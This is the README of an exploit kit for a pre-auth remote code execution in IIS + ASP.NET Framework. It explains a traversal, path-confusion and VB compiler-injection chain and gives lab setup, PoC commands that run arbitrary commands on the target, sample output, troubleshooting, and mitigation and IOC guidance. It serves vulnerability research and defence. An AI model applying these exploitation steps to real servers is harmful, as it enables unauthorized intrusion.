# NemesIIS (CVE-2026-142748)

> Reproducible lab and PoC for the **pre-auth RCE** in IIS + ASP.NET Framework
> (CVE-2026-142748): a single `GET` chains legacy traversal, path/query
> confusion and VB.NET compiler injection. Isolated lab only.

<div align="center">

[![CVE-2026-142748](https://img.shields.io/badge/CVE-2026--142748-red)](https://nvd.nist.gov/vuln/detail/CVE-2026-142748)
![Impact](https://img.shields.io/badge/impact-pre--auth%20RCE-critical)
![Target](https://img.shields.io/badge/target-IIS%20%2B%20ASP.NET%20Framework-5C2D91)
![Python](https://img.shields.io/badge/python-3.x-3776AB?logo=python&logoColor=white)
![CWE](https://img.shields.io/badge/CWE--22%20%7C%20CWE--94-path%20traversal%20%2B%20code%20injection-orange)
[![License: MIT](https://img.shields.io/badge/license-MIT-green)](LICENSE)
![Scope](https://img.shields.io/badge/scope-lab%20only-yellow)

</div>

PoC to reproduce, in an isolated lab, the pre-auth RCE in IIS + ASP.NET
Framework that Microsoft patched on **2026-12-08**.

> **Use only on VMs/systems you own or have written authorization to test.**
> The kit is built for an offline lab (Kali → Windows). Do not expose the VM to
> the Internet and do not point the PoC at third-party targets.

**Kit, PoC, banner and demo by [eduxcode](https://github.com/eduxcode).**

<div align="center">
  <img src="docs/img/cover.png" alt="NemesIIS terminal: CVE-2026-142748 banner and the LIVE, CHECK, WHOAMI and HOST stages of demo.sh against the lab" width="880">
</div>

---

## 1. What the bug is (short version)

- **CVE:** CVE-2026-142748 ("NemesIIS")
- **Component:** .NET Framework / ASP.NET (not ASP.NET Core)
- **Type:** pre-auth RCE, a single GET
- **Target:** IIS with ASP.NET Framework and `targetFramework` < 4.6.2
  (legacy path handling active). On builds before 25H2 the default IIS site is
  enough; no custom application needed. On Windows 11 25H2 the stock WinSxS
  carrier does not compile on its own, so the lab creates a minimal `.aspx`
  (details in section 3.1).
- **Impact:** code runs as the app pool identity
  (usually `IIS APPPOOL\DefaultAppPool`), not as SYSTEM.
- **Fix:** .NET Framework updates from 2026-12-08.
  Fixed `System.Web.dll` builds: `4.8.9366.0` (4.8.1),
  `4.8.4813.0` (4.8), `4.7.4152.0` (4.7).

The chain has three "gadgets":

1. **Legacy traversal:** `...` becomes `..` in `LegacyNormalizePath`; paths
   longer than 259 characters fall into the manual check, which only looks for
   `\..\`.
2. **Path/query confusion:** the cookieless filter `/(X(A))/` does not rewind
   the `savedQuery` pointer together with the backup; a `?` after `..` makes
   part of the query become path.
3. **VB.NET compiler injection:** `#ExternalSource("file")` does not escape
   curly quotes (`" "`) or U+2028; the file name injects VB code. The code lands
   in `Shared Sub New`, which runs before the `PathInfo` exception.

The "carrier" is an `.aspx` that ASP.NET agrees to compile after the traversal.
In the original writeup it is the `default.aspx` of the ASP.NET Web
Administration Tool inside `C:\Windows\WinSxS\*aspnet_webadmin*`, a DCS-compressed
file that compiles as VB.NET. On **Windows 11 25H2** that file is plain text and
depends on master pages/resources, so it does not compile on its own; the kit
creates a minimal carrier at `C:\poc\carrier.aspx` (outside the webroot) for the
lab. The exploited flaw is the same: ASP.NET compiles the file reached by the
traversal and uses the path injected into `#ExternalSource`.

---

## 2. Lab topology

```
+-----------------------------+          +----------------------------------+
| Kali VM                     |  HTTP    | Windows 11 VM                    |
| 192.168.56.10               | -------> | 192.168.56.20                    |
|                             |  :80     | IIS + ASP.NET 4.8.1              |
| python3 nemesiis.py         |          | Default Web Site (C:\inetpub)    |
+-----------------------------+          +----------------------------------+
        Host-only / Bridged (both VMs must see each other)
```

Requirements:

- Windows 11 **Pro, Enterprise or Education** (Home does not ship IIS). If you
  only have Home, use a Windows Server 2022/2025 evaluation VM.
- IIS with ASP.NET 4.x (`setup_windows.ps1` installs it).
- Kali with Python 3 (no extra libraries).
- Both VMs on the same host-only/bridged network.

Recommendations:

- Use **Host-only** (VirtualBox) or **Host-only / vmnet** (VMware) for both
  VMs. Separate NAT usually prevents Kali from reaching Windows.
- Take a **clean snapshot** of the Windows VM before installing any update.
- If possible, install Windows from an ISO older than December 2026 and do
  **not** let Windows Update run before you prepare the target.

---

## 3. Prepare Windows (target)

Inside the Windows VM, open **PowerShell as Administrator** and run:

```powershell
Set-ExecutionPolicy -Scope Process Bypass -Force
cd <folder-where-you-copied-the-kit>
.\setup_windows.ps1
```

> Copy `setup_windows.ps1` to Windows via shared folder, clipboard or `scp`.
> The PoC (`nemesiis.py`) stays on Kali.

The script:

- installs IIS + ASP.NET 4.x (`IIS-ASPNET45`, `IIS-NetFxExtensibility45`,
  `IIS-ISAPIExtensions`, `IIS-ISAPIFilter`);
- brings up the `Default Web Site` and opens TCP 80 in the firewall;
- creates the minimal carrier `C:\poc\carrier.aspx` (outside the webroot);
- shows the VM IP;
- enumerates `C:\Windows\WinSxS\*aspnet_webadmin*` (the `--stock` variant);
- shows the `System.Web.dll` version and tells you whether the 2026-12-08 patch
  is present.

### 3.1 Manual check

```powershell
# Is the site up?
Invoke-WebRequest http://localhost/ -UseBasicParsing | Select-Object StatusCode

# What is the real WinSxS dir? (varies by build/architecture)
Get-ChildItem C:\Windows\WinSxS -Directory -Filter "*aspnet_webadmin*" |
    Select-Object -ExpandProperty Name

# System.Web.dll version
(Get-Item C:\Windows\Microsoft.NET\Framework64\v4.0.30319\System.Web.dll).VersionInfo.FileVersion

# Lab carrier (must exist)
Test-Path C:\poc\carrier.aspx
Get-Content C:\poc\carrier.aspx
```

The carrier is just this:

```aspx
<%@ Page Language="VB" %>
<!DOCTYPE html>
<html><body>NemesIIS carrier</body></html>
```

It lives **outside** the webroot (`C:\poc`) precisely to show the core of the
flaw: ASP.NET compiles an `.aspx` that is not under `C:\inetpub\wwwroot`, reached
by the `...` traversal. On Windows 11 25H2 the stock WinSxS `default.aspx` is
plain text and has dependencies (`WebAdminNoButtonRow.master`,
`App_LocalResources`, etc.), so it is not usable as a carrier; on older builds it
was DCS and compiled on its own.

If the script shows **"patch INSTALLED"**, the target will answer `400 Bad
Request`. To reproduce the "before" state, use a snapshot/VM without the December
2026 cumulative update. The `400` serves as proof of the "after patch" state.

### 3.2 Do not create a `web.config` with a new `targetFramework`

The default site has no `web.config`; that is exactly what keeps legacy path
handling active. If you add `<httpRuntime targetFramework="4.8" />`, the target
stops being vulnerable (useful to demonstrate mitigation, bad for the "before"
state).

During testing a minimal `web.config` with only `<customErrors mode="Off" />`
may appear (for example, if you ran `appcmd`). It does **not** affect
exploitation and does not need to exist. To make the target identical to the
default site, delete it as administrator on the VM:

```powershell
Remove-Item C:\inetpub\wwwroot\web.config -ErrorAction SilentlyContinue
Remove-Item C:\inetpub\wwwroot\navigationBar.ascx -ErrorAction SilentlyContinue
```

---

## 4. Prepare Kali (attacker)

The PoC uses **only the Python 3 standard library** (raw socket). No need to
install `requests`, `pwntools`, etc.

```bash
cd /home/kali/pentest/nemesiis
chmod +x demo.sh
python3 --version
```

Test connectivity:

```bash
ping -c 2 192.168.56.20
curl -I http://192.168.56.20/
```

`curl` should show `HTTP/1.1 200 OK` and `Server: Microsoft-IIS/10.0`.

> **Network:** on this Kali the main interface is `10.0.2.15` (NAT). If the
> Windows VM is also on NAT, they can't see each other. Put both on
> **host-only** or **bridged** (in VirtualBox/VMware) before testing.

> **Why a raw socket?** `requests`/`urllib3` normalize `\` and `/..`, which
> breaks Gadget B. The PoC sends the exact bytes.

---

## 5. Run the PoC

### 5.1 Verification (does not run a command)

```bash
python3 nemesiis.py --target http://192.168.56.20 --check
```

Expected output when vulnerable (the credits banner prints on every run; use
`--no-banner` to omit it in scripts):

```
 _   _ _____ __  __ _____ ____ ___ ___ ____
| \ | | ____|  \/  | ____/ ___|_ _|_ _/ ___|
|  \| |  _| | |\/| |  _| \___ \| | | |\___ \
| |\  | |___| |  | | |___ ___) | | | | ___) |
|_| \_|_____|_|  |_|_____|____/___|___|____/
  CVE-2026-142748  ·  IIS + ASP.NET pre-auth RCE  ·  by eduxcode

[01] SETUP        http://192.168.56.20:80
     → mode       check
     → carrier    poc/carrier.aspx
     → geometry   trav=4 s=32 backtracks=14

[02] SEND         1 request(s) · nonce 1a2b3c4d
     → [1/1] poc/carrier.aspx  seg 245/255 bytes

[03] RESULT       HTTP/1.1 200 OK
     ✓ VULNERABLE  pre-auth execution confirmed
     → body    NEMESIIS-RCE:DESKTOP-XXXX
     → header  X-NemesIIS:1a2b3c4d
```

The host name comes from `System.Environment.MachineName`; the header is a
random nonce. If you repeat with the same nonce/path you may get a `500` because
`Shared Sub New` runs once per compilation. The script draws new padding on each
attempt.

### 5.2 Run a command

By default the command goes in the `X-Cmd` header (no size limit, slashes
allowed):

```bash
python3 nemesiis.py --target http://192.168.56.20 --cmd "whoami"
python3 nemesiis.py --target http://192.168.56.20 --cmd "cmd /c hostname & ver"
python3 nemesiis.py --target http://192.168.56.20 --cmd "cmd /c whoami /priv"
python3 nemesiis.py --target http://192.168.56.20 --cmd "cmd /c dir C:\\inetpub\\wwwroot"
```

Expected output:

```
[03] RESULT       HTTP/1.1 200 OK
     ✓ RCE confirmed  command executed on the target
     ────────────────────────────────────────────────────────────
iis apppool\defaultapppool
     ────────────────────────────────────────────────────────────
```

### 5.3 Carrier and geometry (if you need to tune)

The kit default is `--carrier poc/carrier.aspx` with `--traversals 4` and
`--s-count 32` (`s = 4 × traversals + 16`). This geometry was verified on
Windows 11 25H2 and keeps the path inside the legacy branch window without
blowing the URL limit.

If you swap the carrier (for example, to the stock WinSxS `default.aspx`), the
offset changes. For the stock variant:

```bash
python3 nemesiis.py --target http://192.168.56.20 --check --stock
# or pin the directory:
python3 nemesiis.py --target http://192.168.56.20 --check \
  --winsxs amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75
```

On 25H2 the stock `default.aspx` does not compile (master/resource
dependencies), so the variant that works in the lab is the `C:\poc\carrier.aspx`
carrier.

Manual tuning:

```bash
# other geometry (trav=3 -> s=28, trav=5 -> s=36, ...)
python3 nemesiis.py --target http://192.168.56.20 --check --traversals 5 --s-count 36

# carrier at another path, relative to the drive root
python3 nemesiis.py --target http://192.168.56.20 --check --carrier "poc/other.aspx"
```

The lab rule of thumb: `s_count = 4 * traversals + 16` (two values work: `+16`
and `+18`). For the stock WinSxS carrier the offset rises to `+24`/`+26`.

### 5.4 See the raw request (for Burp Repeater)

```bash
python3 nemesiis.py --target http://192.168.56.20 --check --dry-run
```

Copy the `GET ... HTTP/1.1` line + headers into Burp Repeater. Burp sends the
bytes as-is. Do not use "Normalize path".

### 5.5 Guided demo (with pauses)

```bash
./demo.sh http://192.168.56.20
# or, for the stock writeup variant:
WINSXS=amd64_netfx4-... ./demo.sh http://192.168.56.20
```

---

## 6. Troubleshooting

| Symptom | Likely cause | What to do |
|---|---|---|
| Bare `400 Bad Request` (11 bytes) | **Patched** build | Check `System.Web.dll`; use a snapshot without the patch for the "before" state. |
| `400` with `maxUrlLength` | ASP.NET rejected on size before compiling | Lower `--s-count`/`--traversals`; use the default site without a `web.config`. |
| `404` on every candidate | Carrier missing or wrong geometry | `Test-Path C:\poc\carrier.aspx`; run `setup_windows.ps1`; adjust `--s-count`. |
| `500 Cannot use a leading ..` | Geometry out of window | Try `--s-count 34` (or `s = 4*trav + 18`) and check `--traversals`. |
| `500 The resource object ... PageTitle` | Stock WinSxS carrier on 25H2 (text with dependencies) | Use the lab carrier (`--carrier poc/carrier.aspx`, default). |
| `500 BC30035 Syntax error` | Syntax bug in the injected VB (e.g. `&O` is an octal literal) | Use the current kit version; do not swap `&w` for `&o`. |
| `500` after ~0.5 s | The page compiled as C# (`defaultLanguage="c#"`) | The default site has no such thing; remove `defaultLanguage` from the lab `web.config`. |
| `403` three in a row | Request Filtering / URLScan / WAF | Lab: temporarily disable the filter/URLScan. |
| `500` on the second attempt | `.cctor` runs once per compilation | The script already randomizes the path; do not reuse the same nonce/uniq. |
| Timeout / connection refused | VM NAT or firewall | Use host-only/bridged; open TCP 80; test `curl` from Kali. |
| `CreateObject` failed | Policy blocks WScript.Shell | Use another vector in the lab or just `--check` mode. |
| Empty body on exec | Command has no stdout or `Response.Write` did not flush | Use `--check` to confirm; try `cmd /c echo test`. |

---

## 7. Detection and mitigation

### Fix

1. Apply the .NET Framework updates from **2026-12-08** (Windows Update /
   Microsoft catalog). Reboot.
2. Confirm the `System.Web.dll` version:
   - 4.8.1 → `4.8.9366.0` or higher
   - 4.8 → `4.8.4813.0` or higher
   - 4.7 → `4.7.4152.0` or higher
3. If you can't update yet: raise `httpRuntime targetFramework` to **≥ 4.6.2**
   (turns off legacy path handling). `Switch.System.IO.UseLegacyPathHandling=false`
   only works if the app actually targets the new version; test it.
4. IIS on the **Classic** pipeline was not exploitable in the lab, but that is
   not a fix.
5. `sessionState cookieless="UseCookies"` does **not** fix it (the filter stays
   active).
6. WAF/Cloudflare/Akamai had temporary protection; it does not replace the patch.

### IOC / hunting

Look for, within a single URL:

- `/(X(` or `/(S(` (cookieless)
- repeated `...` (`/.../.../...`)
- `%E2%80%9D` (curly quote) and `%E2%80%A8` (U+2028)
- `WinSxS` and `aspnet_webadmin`
- `default.aspx/` followed by padding and `..?\..`

In IIS logs, the `cs-uri-stem`/`cs-uri-query` field may appear decoded or
truncated; correlate with `400`, `404` and `500` in the same window and with
requests to `aspnet_webadmin`. Preserve the logs before applying the patch.

### References

- Searchlight Cyber — technical writeup:
  <https://www.slcyber.io/research/nemesiis-writeup>
- Microsoft — advisory CVE-2026-142748:
  <https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-142748>
- Cyber Security News — in-the-wild exploitation:
  <https://cybersecuritynews.com/nemesiis-microsoft-iis-rce/>
- Public PoCs used as a basis:
  - <https://github.com/dinosn/CVE-2026-142748>
  - <https://github.com/stevenyu113228/nemesiis-cve-2026-142748>

---

## 8. Kit files

| File | Purpose |
|---|---|
| `nemesiis.py` | Unified PoC: `--check` (marker) and `--cmd` (runs and reflects stdout). |
| `setup_windows.ps1` | Sets up IIS/ASP.NET, firewall, creates the lab carrier and checks the patch. |
| `demo.sh` | Guided demo: runs `--check` and `--cmd` in sequence, with pauses. |
| `README.md` | This guide (research, lab and PoC usage). |

---

## 9. Disclaimer

This material is educational and was written for an isolated lab. Exploiting
systems without authorization is a crime in most jurisdictions (including
Brazil, Law 12.737/2012). Use it only on VMs you own, with a snapshot and an
isolated network. The flaw was already fixed by Microsoft on 2026-12-08.
